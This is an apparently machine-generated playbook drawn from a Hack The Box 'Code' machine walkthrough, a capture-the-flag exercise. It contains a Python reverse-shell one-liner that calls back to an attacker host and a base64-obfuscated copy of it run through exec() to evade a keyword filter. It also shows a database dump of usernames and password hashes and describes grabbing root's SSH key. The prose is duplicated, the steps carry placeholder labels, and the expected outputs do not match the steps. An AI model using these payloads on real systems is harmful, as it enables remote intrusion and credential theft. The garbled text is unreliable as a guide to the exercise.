# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E7E16BD8893859CA`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Code/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Code/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Page Check Very sadly, It still not worked. Then I guess we can use ssh to login, the fact told us I am right, 2, shell as root When I want to check the source code of backy.sh, I can only see the messy code. The work flow I guess would be Back up and synchronize the specified path, and then save it to the destination directory For root, same process but /root is blacklisted, Then just download it to your local machine and extract it, you can get the id_rsa of root shell, and you can also use it to login as root.

## Concept

1, Recon Page Check Very sadly, It still not worked. Then I guess we can use ssh to login, the fact told us I am right, 2, shell as root When I want to check the source code of backy.sh, I can only see the messy code. The work flow I guess would be Back up and synchronize the specified path, and then save it to the destination directory For root, same process but /root is blacklisted, Then just download it to your local machine and extract it, you can get the id_rsa of root shell, and you can also use it to login as root.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, hashcat

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b5:b9:7c:c4:50:32:95:bc:c2:65:17:df:51:a2:7a:bd (RSA)
|   256 94:b5:25:54:9b:68:af:be:40:e1:1d:a8:6b:85:0d:01 (ECDSA)
|_  256 12:8c:dc:97:ad:86:00:b4:88:e2:29:cf:69:b5:65:96 (ED25519)
5000/tcp open  http    Gunicorn 20.0.4
|_http-title: Python Code Editor
|_http-server-header: gunicorn/20.0.4
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
export RHOST="{target_ip}";export RPORT=443;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [](http://{target_ip}:5000/#)

Use of restricted keywords is not allowed.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```text
import base64

# Base64 编码的字符串
encoded_code = "ZXhwb3J0IFJIT1NUPSIxMC4xMC4xNi4xMiI7ZXhwb3J0IFJQT1JUPTQ0MztweXRob24zIC1jICdpbXBvcnQgc3lzLHNvY2tldCxvcyxwdHk7cz1zb2NrZXQuc29ja2V0KCk7cy5jb25uZWN0KChvcy5nZXRlbnYoIlJIT1NUIiksaW50KG9zLmdldGVudigiUlBPUlQiKSkpKTtbb3MuZHVwMihzLmZpbGVubygpLGZkKSBmb3IgZmQgaW4gKDAsMSwyKV07cHR5LnNwYXduKCIvYmluL2Jhc2giKSc="

# 解码为原始代码
decoded_code = base64.b64decode(encoded_code).decode('utf-8')

print("🔍 解码后的代码如下：\n")
print(decoded_code)

# 执行代码（⚠️ 小心使用）
exec(decoded_code)
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** print([u.username for u in db.session.query(User).all()])

print([u.password for u in db.session.query(User).all()])

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ['development', 'martin'] 
['759b74ce43947f5f4c91aeddc3e5bad3', '3de6f30c4a09c27fc71932bfc68474be']

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Code/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Code/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
